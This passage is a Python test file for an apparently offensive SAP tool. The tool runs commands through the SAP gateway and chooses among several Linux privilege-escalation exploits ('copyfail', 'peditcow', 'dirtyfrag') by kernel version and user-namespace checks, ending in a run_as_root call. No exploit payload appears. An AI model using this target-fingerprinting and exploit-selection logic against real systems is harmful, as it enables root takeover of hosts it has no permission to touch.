    fake = _exec_gw_canned({
        ("uname", "-r"): ["6.4.0-150600-default"],
        ("uname", "-m"): ["x86_64"],
        ("ls",    "/etc/modprobe.d/"): [""],
        ("cat",   "/proc/sys/user/max_user_namespaces"): ["28633"],
        ("cat",   "/proc/sys/kernel/unprivileged_userns_clone"): [""],
        ("unshare", None): ["PC_NS_OK_42"],
    })
    fake_blob = {"hex": "deadbeef", "size": 700000, "sha256": "abc"}
    with patch("sapmap_exploit.execute_gw_command", side_effect=fake), \
         patch("sapmap_peditcow._load_blob", return_value=fake_blob):
        out = check_peditcow(_node())
    assert out["vulnerable"] is True
    assert out["kernel_in_window"] is True
    assert out["userns_ok"] is True
    assert "deterministic" in out["reason"]


def test_peditcow_kernel_parser_boundary_5_18():
    """5.18 is the inclusive lower bound — must accept."""
    from sapmap_peditcow import _parse_kernel, _kernel_in_window
    assert _parse_kernel("5.18.0-generic") == (5, 18)
    assert _kernel_in_window("5.18.0-generic") is True


def test_peditcow_kernel_parser_boundary_7_1_excluded():
    """7.1 is the exclusive upper bound (fix lands in 7.1-rc7) —
    must reject any 7.1+ release."""
    from sapmap_peditcow import _kernel_in_window
    assert _kernel_in_window("7.1.0-rc7") is False
    assert _kernel_in_window("7.1.5-stable") is False


def test_peditcow_kernel_parser_unparseable_string():
    """Garbage kernel strings — out-of-window, not a crash."""
    from sapmap_peditcow import _parse_kernel, _kernel_in_window
    assert _parse_kernel("") is None
    assert _parse_kernel("not-a-version") is None
    assert _kernel_in_window("") is False


# ===========================================================================
# Auto-picker — peditcow preference order
# ===========================================================================

def test_auto_picker_prefers_copyfail_over_peditcow():
    """When both copyfail and peditcow are viable, copyfail wins —
    purer delivery (pure Python, no on-disk binary)."""
    from sapmap_lpe_auto import check_linux_lpe
    n = _node()
    with patch("sapmap_copyfail.check_copyfail",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "all green"}), \
         patch("sapmap_dirtyfrag.check_dirtyfrag",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "all green"}), \
         patch("sapmap_peditcow.check_peditcow",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "all green"}):
        state = check_linux_lpe(n)
    assert state["method"] == "copyfail"
    assert n.linux_lpe_method == "copyfail"


def test_auto_picker_prefers_peditcow_over_dirtyfrag_when_copyfail_fails():
    """copyfail not viable + peditcow viable + dirtyfrag viable →
    peditcow wins (deterministic single-shot beats race retry)."""
    from sapmap_lpe_auto import check_linux_lpe
    n = _node()
    with patch("sapmap_copyfail.check_copyfail",
                return_value={"vulnerable": False, "kernel": "6.0", "reason": "patched"}), \
         patch("sapmap_dirtyfrag.check_dirtyfrag",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "rxrpc ok"}), \
         patch("sapmap_peditcow.check_peditcow",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "userns ok"}):
        state = check_linux_lpe(n)
    assert state["method"] == "peditcow"
    assert n.peditcow_vulnerable is True


def test_auto_picker_falls_through_to_dirtyfrag_when_userns_disabled():
    """copyfail patched + peditcow blocked by userns sysctl +
    dirtyfrag viable → dirtyfrag wins."""
    from sapmap_lpe_auto import check_linux_lpe
    n = _node()
    with patch("sapmap_copyfail.check_copyfail",
                return_value={"vulnerable": False, "kernel": "6.0", "reason": "patched"}), \
         patch("sapmap_peditcow.check_peditcow",
                return_value={"vulnerable": False, "kernel": "6.0",
                              "reason": "user namespaces disabled"}), \
         patch("sapmap_dirtyfrag.check_dirtyfrag",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": "rxrpc ok"}):
        state = check_linux_lpe(n)
    assert state["method"] == "dirtyfrag"
    assert n.peditcow_vulnerable is False


def test_force_env_var_accepts_peditcow():
    """SAPMAP_LPE_FORCE=peditcow must override the preference order
    even when copyfail would have won."""
    from sapmap_lpe_auto import check_linux_lpe
    n = _node()
    with patch.dict(os.environ, {"SAPMAP_LPE_FORCE": "peditcow"}), \
         patch("sapmap_copyfail.check_copyfail",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": ""}), \
         patch("sapmap_dirtyfrag.check_dirtyfrag",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": ""}), \
         patch("sapmap_peditcow.check_peditcow",
                return_value={"vulnerable": True, "kernel": "6.0", "reason": ""}):
        state = check_linux_lpe(n)
    assert state["method"] == "peditcow"


def test_peditcow_run_as_root_no_blob_returns_clean_error():
    """When the vendored blob is missing, run_as_root must return a
    clean ok=False without making any SAPXPG calls — so the picker
    can fall through to dirtyfrag cleanly."""
    from sapmap_peditcow import run_as_root
    with patch("sapmap_peditcow._load_blob", return_value=None), \
         patch("sapmap_exploit.execute_gw_command") as gw:
        out = run_as_root(_node(), "id")
    assert out["ok"] is False
    assert "build.sh" in out["error"]
    gw.assert_not_called()
